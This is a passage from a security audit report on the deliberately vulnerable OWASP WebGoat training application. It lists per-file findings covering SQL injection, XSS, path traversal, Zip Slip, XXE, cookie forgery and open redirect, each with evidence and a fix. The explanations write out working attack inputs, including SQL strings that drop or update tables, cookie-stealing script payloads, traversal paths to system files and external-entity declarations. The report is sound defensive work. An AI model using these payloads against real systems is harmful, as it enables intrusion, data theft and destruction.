          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` claim is attacker-controlled since it comes from an unverified JWT header (the token is parsed only after key resolution) and is concatenated directly into the SQL query. An attacker submits a token with e.g. `kid = "x' UNION SELECT '<base64-secret>' FROM ... --"` (or a known key id after enumerating the table via UNION/error-based injection) to make the resolver return a key they know, then signs a forged token with `username = "Tom"` to pass verification. Depending on the backend, the injection can also be escalated to stacked queries (UPDATE/DELETE/INSERT against the database). Impact: authentication bypass via JWT forging plus SQL injection against the backing database. The fix is to use a `PreparedStatement` with a bound parameter and validate the `kid` value against a strict allowlist.

### [LOW] Disclosure of SQL exception details in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:81`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
return failed(this).output(errorMessage[0]).build();
```
- **Explanation**: The raw `SQLException` message is returned to the client in the HTTP response, leaking database internals (table/column names, SQL syntax fragments) that facilitate exploitation of the SQL injection above.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Secret password written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated admin password is logged at INFO level, merely Base64-encoded (encoding, not encryption — trivially reversible). Any user or attacker with read access to application logs can retrieve and decode this credential and use it to authenticate as the Admin account, gaining elevated access. Secrets should never be written to logs in any recoverable form.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via unsanitized user input in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The raw `username` parameter is embedded into the response (`output(username)`), while only `\n`→`<br/>` substitution and a blacklist of `<p>`/`<div>` are applied. No HTML encoding is performed. An attacker can submit e.g. `<br/><img src=x onerror=alert(document.cookie)>admin`, which passes the filter (`<br/>` precedes `admin`) and is reflected back. If the client renders the `output` field of the `AttackResult` as HTML (which WebGoat's lesson UI does), arbitrary JavaScript executes in the victim's session (reflected XSS). The blacklist approach (blocking only `<p>`/`<div>`) does not prevent other tag/event-handler injection. The fix is to HTML-encode the output before returning it.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt (SHA-256 instead of a password KDF)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33-38`
- **CWE**: CWE-916 (and CWE-759 for the static salt)
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with a single fast SHA-256 digest using a shared static salt rather than a salted, deliberately slow password-hashing scheme (bcrypt/Argon2/PBKDF2). Since the same static salt and username are used for all users, an attacker who obtains the stored hashes can attack them at GPU speeds and use precomputed cross-user comparisons (identical passwords yield identical hashes once username is accounted for trivially). If any hash leaks (e.g., via this "display" object exposed to admin endpoints), passwords can be brute-forced almost instantly. Impact: credential compromise on hash disclosure.

### [LOW] Password-derived hash material exposed in a display object intended for user listing
- **File**: `src/main/java/org/owasp/lessons/../missingac/DisplayUser.java:18,25`
- **CWE**: CWE-200
- **Evidence**:
```
private String userHash;
...
this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: `DisplayUser` is described as a display/view object for admins to view user attributes, yet it carries `userHash`, which is derived directly from the user's plaintext password and static salt. If serialized to admin-facing API responses (the class is a `@Getter` POJO, so it serializes by default), it discloses verifiable password-derived credentials to anyone who can reach that endpoint (or any other caller of this DTO), enabling offline password cracking.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user-creation endpoint (broken access control / mass assignment)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Mass Assignment)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` handler performs no authentication/authorization check and accepts an attacker-controlled `User` object directly from the request body and persists it. Any authenticated (or, depending on global config, even anonymous) user can create arbitrary accounts — including accounts with admin role attributes if the `User` model binds role fields (mass assignment). The `access-control/users-admin-fix` variant is also writable via POST even though its GET counterpart enforces an admin check, showing inconsistent access control. Impact: privilege escalation through creation of accounts with elevated roles or takeover-able credentials.

### [MEDIUM] Exposure of password hashes/salted credentials to non-privileged users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-522
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Both `listUsers()` and `usersService()` list all users and build `DisplayUser` objects seeded with `PASSWORD_SALT_SIMPLE`, without any admin check (unlike `usersFixed`, which does check `isAdmin()`). Any user can retrieve other users' credential material (hashes/salted password data as rendered/displayed by `DisplayUser`), enabling offline cracking of other accounts. Impact: account compromise of non-admin or all users via the unauthenticated-ish list endpoint.

### [LOW] Hardcoded password salts in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:7-8`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
```
- **Explanation**: Static, source-controlled salt constants are used for password hashing. Anyone with access to the codebase (or the shipped artifact) knows the salts, weakening per-user salt protection and enabling precomputation of hash tables for the exposed hashes.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any allow-list or scheme/host validation. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `url=//evil.example.com`), and the server responds with a 302 redirect to the attacker-controlled site. Because the redirect originates from the trusted application domain, it can be abused for phishing, credential harvesting, and to lend credibility to malicious links in phishing campaigns; it may also facilitate OAuth/token-leak flows if authorization codes are passed via redirect URIs.

Note: the comment indicates this is an intentionally vulnerable lesson endpoint (WebGoat training target); if deployed beyond the isolated training context, the finding stands as a real exploitable open redirect.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in file upload destination
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22 (and CWE-434 for the unvalidated upload)
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken directly from the request and never sanitized or canonicalized before being used to build the target `File` (line 51). An attacker can supply a value such as `../../../../etc/cron.d/exploit` (or `..\..\...\WebShell.jsp` on Windows), causing `createNewFile()`/`copy()` to write arbitrary attacker-controlled bytes outside the intended upload directory, e.g. overwriting configuration files, cron jobs, or web application files. Only the *detection* of the traversal (`attemptWasMade`, line 55) is implemented for the lesson — it happens **after** the file has already been copied, so the malicious write still succeeds.

### [HIGH] Arbitrary file write via user-controlled username in path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
```
- **Explanation**: `username` is concatenated into the directory path without validation. When `execute()` is invoked (line 48), a caller-supplied `username` containing traversal sequences (e.g. `../../..`) resolves the upload directory outside `webGoatHomeDirectory`. Additionally, line 72 calls `FileSystemUtils.deleteRecursively(uploadDirectory)`, so a crafted `username` lets an attacker point the cleanup routine at an arbitrary directory and have its entire contents recursively deleted before files are written there — enabling both arbitrary file placement and destructive directory removal (impact amplified by CWE-73/CWE-78 behavior on the host filesystem).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via naive "../" removal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: `String.replace("../", "")` strips the literal sequence only once per occurrence and leaves equivalent traversal payloads intact. An attacker can bypass it with `....//` (which collapses back to `../` after one removal pass in nested occurrences) or with encoded/absolute forms like `..%2f` (if decoded before sanitization) or `/etc/passwd`-style absolute paths. The sanitized `fullName` is passed to the base handler which writes/reads files under the user profile directory, allowing arbitrary file write/read outside the intended directory. A canonicalization-then-validation approach (resolve path and verify it stays within the base directory) is required.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in `id` parameter bypassing naive query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check inspects the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker can send `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg` (or use `..%2f`, double encoding, etc.) so the query string contains neither a literal `..` nor `/`, while the decoded `id` resolves outside `catPicturesDirectory`. Since `new File(parent, child)` with an absolute or `../` child escapes the base directory, the file contents are returned to the attacker — arbitrary file read on the server (e.g., the secret file placed in the parent directory, or OS files like `/etc/passwd` via `..%2f..%2f..%2f..%2fetc%2fpasswd%00`-style traversal in classic setups). There is no canonicalization (`getCanonicalPath`) or allowlist of `id` values.

### [MEDIUM] Information disclosure: directory listing of the picture folder returned on miss
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns the full listing of the server-side directory (`catPicture.getParentFile().listFiles()`), including the location of `path-traversal-secret.jpg` and any other files in the directory tree, to unauthenticated callers. This directly reveals filesystem structure and helps an attacker target the traversal above.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unsanitized zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-23
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to build the extraction path without validation or canonicalization. An attacker uploads a zip whose entry name contains `../` (e.g. `../../../../../../tmp/evil.jsp` or overwriting application config/startup files). `new File(parent, "../...")` escapes the temp directory and `Files.copy` writes attacker-controlled content to arbitrary filesystem locations the server process can access, leading to remote code execution (e.g., overwriting scripts, cron jobs, or webapp files). Mitigation would be validating that the canonical path of each entry remains within the target directory before extraction.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Session/authorization cookie without cryptographic integrity allows user spoofing
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-565
- **Evidence**:
```
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
      ...
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The authentication state is carried entirely in the client-controlled `spoof_auth` cookie. `cookieLoginFlow` trusts the decoded value as the authenticated identity without any server-side session validation or MAC/signature check. If `EncDec.encode/decode` is merely an encoding (e.g., Base64) or a weak/known cipher without an integrity tag, an attacker can craft a cookie decoding to `tom` and log in as that user (the lesson's stated goal), i.e., full authentication bypass for any known username.

### [LOW] Exception message leaked to client in decode failure path
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
      return failed(this).output(e.getMessage()).build();
```
- **Explanation**: Internal exception details from the cookie decoding routine are returned verbatim in the HTTP response, potentially revealing implementation details (cipher/encoding internals) that aid an attacker in forging valid cookie values.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie "encoding" uses reversible obfuscation instead of cryptography, allowing attackers to forge valid cookie values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
...
decoded = revert(decoded);
return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: The encode/decode scheme is a fully reversible, keyless transformation (lowercase + append salt + reverse + hex + Base64). The static "salt" is merely obfuscation — it travels embedded in every encoded value, so an attacker who observes one cookie value can recover it by decoding. More importantly, `decode()` never verifies the salt: it blindly strips the last 10 characters, so any attacker-supplied Base64/hex/reversed string is accepted as a valid decoded value. There is no MAC or signature, so cookie integrity/authentication is not enforced and an attacker can forge arbitrary cookie values (e.g., session/identity spoofing in the spoof-cookie lesson's trust boundary). Additionally, `toLowerCase()` on line 25 corrupts case-sensitive data and, depending on the cookie's role, can enable collision/tampering tricks.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection in user-supplied parameter concatenated into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL string and executed via `Statement.executeQuery()` with no parameterization or sanitization. An attacker can submit e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to extract arbitrary data from the database (passwords, cookies), or terminate the literal and append/modify statements (stacked-query attempts like `'; DELETE ...` where the driver permits). Error messages are also echoed back to the user (`sqle.getMessage()` at line 90), aiding blind/error-based enumeration. Impact: full disclosure of database contents via a remotely reachable `POST /SqlInjectionAdvanced/attack6a` endpoint. Fix: use a `PreparedStatement` with a bound parameter and avoid reflecting raw SQL errors to clients.

_Note: this is an intentionally vulnerable WebGoat training endpoint; the injection is deliberate by design, but the code pattern is a genuine exploitable SQL injection._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The unvalidated, unencoded request parameter `action_string` is concatenated directly into the SQL statement and executed via a plain `Statement` instead of a parameterized `PreparedStatement`. An attacker can inject arbitrary SQL, e.g. `x%'; DROP TABLE access_log; --` (which this lesson's success condition actually depends on — the table gets dropped), or use UNION/error-based payloads. The raw `SQLException.getMessage()` is also echoed into the response (lines 79–82, 91), enabling error-based SQL injection data exfiltration and reflected XSS if the exception message contains attacker-controlled content rendered without encoding. Impact: full manipulation/destruction of the database contents and potential data disclosure. (Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the flaw is real in the code as written.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation of `userid` into prepared statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `Login_Count` is bound as a parameter, the `userid` value is concatenated directly into the query string from the attacker-controlled `userid` request parameter. An attacker can supply e.g. `userid=1 OR 1=1` (or UNION/stacked clauses depending on the DB) to return arbitrary rows from `user_data`, bypassing the intended row restriction and dumping other users' data (the lesson even succeeds on ≥6 rows). The PreparedStatement protects only the first parameter, not the concatenated one.

### [MEDIUM] Reflected XSS via unescaped user input echoed in error/success output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` value (which failed numeric parsing, so it can be arbitrary text) and the query string containing raw `accountName` are returned to the client as HTML output with no encoding. An attacker can craft a link with `login_count=<script>...</script>` or `userid=<img src=x onerror=...>` and execute JavaScript in the victim's browser (session/credential theft, CSRF against the WebGoat session). The same unsanitized echo appears at lines 82, 90, 97, 104, and 114.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` are attacker-controlled request parameters concatenated directly into the SQL query and executed with a plain `Statement`. An attacker can terminate the string literal (e.g. `name = ' OR 1=1 --`) to bypass authentication or dump all employee records, compromising confidentiality of the whole table. Fix by using a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected XSS via database values and exception messages rendered in HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:66,89,95`
- **CWE**: CWE-79
- **Evidence**:
```java
output.append(generateTable(results));
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: `generateTable` interpolates raw result values (`results.getString(i)`) and exception messages into HTML without encoding. An attacker who can inject a stored value via the SQL injection above (e.g. `<script>alert(1)</script>` in employee fields) achieves stored XSS, and crafted input causing exceptions can reflect malicious script into other users' responses.

### [LOW] SQL Injection into audit log write (second-order injection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-138`
- **CWE**: CWE-89
- **Evidence**:
```java
action = action.replace('\'', '"');
...
"INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The single-quote replacement is an incomplete, hand-rolled escaping attempt; other characters (backslash in MySQL configs, double quotes in ANSI mode, newline/statement-termination sequences depending on driver) can still break out of the literal, letting an attacker tamper with or inject into the `access_log` table. Use a `PreparedStatement`.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in lesson endpoint via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: User-supplied `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `statement.execute()`. An attacker can inject arbitrary SQL (e.g., `name='; UPDATE employees SET salary=100000 WHERE auth_tan='3SL99A'--`), enabling data exfiltration via stacked queries or UNION, and unauthorized modification of any employee records. Impact is mitigated only by being an intentional training lesson inside the sandboxed WebGoat HSQLDB database, but the pattern is a real exploitable injection in the deployed application.

### [LOW] Reflected error message without encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: The raw SQL exception message, which may echo attacker-controlled input (e.g., from an injected query causing an HSQLDB error containing the payload), is returned in the response output without HTML encoding, allowing reflected XSS if the client renders it as HTML.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Unsafe deserialization of user-controlled XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized directly with XStream with no security framework configured (no `XStream.addPermission`/`denyTypes` hardening). An attacker can submit a crafted XML payload instantiating arbitrary classes on the classpath (e.g., `ProcessBuilder`, dynamic proxy/Gadget chains as in CVE-2013-7285), leading to remote code execution. The lesson itself is intentionally vulnerable, but in a real application this pattern is a critical RCE sink. Mitigation: set up XStream's security framework (`setupDefaultSecurity`), restrict allowed types, or use a safe data format.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.success(this).feedback(...).output(cart.toString()).build();
```
- **Explanation**: The user-supplied `field1` parameter is concatenated directly into an HTML string and returned in the response body (`output(cart.toString())`) without any HTML encoding or output escaping. An attacker who crafts a link (or form) with `field1=<script>alert(document.cookie)</script>` causes arbitrary JavaScript to execute in the browser of any user who visits the crafted URL. Note the `XSS_PATTERN` check is not a defense — it only *detects* the payload for lesson purposes, does not sanitize it, and is trivially bypassed (e.g., `<script >`, `<ScRiPt/src=...>`, event handlers like `<img src=x onerror=alert(1)>`), which would then also pass through to the reflected output. This endpoint is intentionally vulnerable as a teaching lesson, but the unsanitized reflection is a real, exploitable XSS in any deployed instance.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-supplied XML document (`@RequestBody String commentStr`) and passes it to `comments.parseXml(..., false)` — the `false` flag indicates DTDs/external entities are not disabled. An attacker submits a comment containing a DTD with an external entity (e.g. a `file:///` or `http://` SYSTEM identifier) to read arbitrary local files such as the per-user `secret.txt` under `webGoatHomeDirectory/XXE/<user>/`, or to perform blind SSRF (OOB data exfiltration to an attacker-controlled host, e.g. WebWolf). Since parsing happens before any output is returned, this is a blind XXE exploitable via out-of-band retrieval or error-based file disclosure, allowing arbitrary file read on the server and server-side request forgery. The parser must be configured with `disallow-doctype-decl`, disabled external general/parameter entities, and no external DTD loading.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when security controls are disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74-79`
- **CWE**: CWE-611
- **Evidence**:
```java
// TODO fix me disabled for now.
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The XML parser hardening is only applied conditionally. Whenever `parseXml` is invoked with `securityEnabled == false`, the `XMLInputFactory` keeps its defaults, allowing external DTD/entity resolution. An attacker who controls the `xml` string (user-supplied comment content) can supply a DOCTYPE with an external entity (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read local files, perform internal SSRF (`http://169.254.169.254/...`), or cause denial of service via entity-expansion ("billion laughs"). The correct fix is to unconditionally disable external DTD/schema access and external entities (also set `SUPPORT_DTD` to `false`).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

_No vulnerabilities found._

This is an intentionally vulnerable lesson endpoint (WebGoat XXE exercise) — the XXE itself is by design in `comments.parseXml(commentStr, false)`. No unintended vulnerabilities (secrets, injection beyond lesson scope, access control flaws) are present in this file.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via unvalidated XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The attacker-controlled request body (`@RequestBody String commentStr`) is parsed as XML with DTD/external entities enabled (the `false` flag disables secure processing, as confirmed by the lesson's own sample DTD at lines 83–88 that references `file:` entities and exfiltrates via an HTTP request). An attacker can submit a payload with an external entity such as `<!ENTITY xxe SYSTEM "file:/etc/passwd">` to read local files from the server, or use `http:/https:` entities to perform SSRF against internal services. The parsed entity content ends up in `comment.getText()`, which is stored in `CommentsCache` and rendered to other users, so the exfiltrated file contents are also reflected back. Note: in WebGoat this is an intentionally vulnerable lesson endpoint, but as shipped it is a real, exploitable XXE/SSRF sink reachable by any authenticated user.

### [LOW] Verbatim exception stack trace returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Raw stack traces from XML parsing failures are returned in the HTTP response, disclosing internal class names, file paths, and library versions that aid attackers in fingerprinting and crafting further attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via unsanitized upload filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-controlled `multipartFile.getOriginalFilename()` is directly resolved against the per-user directory without normalization or validation. An attacker crafts a multipart request with filename like `../../otheruser/.ssh/authorized_keys` or `../../../../etc/cron.d/pwn`, causing the upload to be written (or a file to be deleted, via `deleteIfExists`) anywhere the process can write, outside the intended user directory. Impact: arbitrary file write/deletion, potentially remote code execution by overwriting server-controlled files.

### [MEDIUM] Reflected XSS via `uploadSuccess` request parameter
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:112-114`
- **CWE**: CWE-79
- **Evidence**:
```java
var uploadMessage = request.getParameter("uploadSuccess");
if (StringUtils.hasText(uploadMessage)) {
  modelAndView.addObject("uploadSuccess", uploadMessage);
```
- **Explanation**: The raw, attacker-controlled `uploadSuccess` query parameter is passed into the model and rendered by the `files` view. Unless the template escapes it, a link like `/files?uploadSuccess=<script>...</script>` executes script in the victim's browser, enabling session theft or actions as the authenticated user. Even with Thymeleaf default escaping this relies on the template; the controller adds no constraint to the known constant values.

### [LOW] Reflected XSS-ish in generated link via filename (stored XSS via crafted filename)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:125`
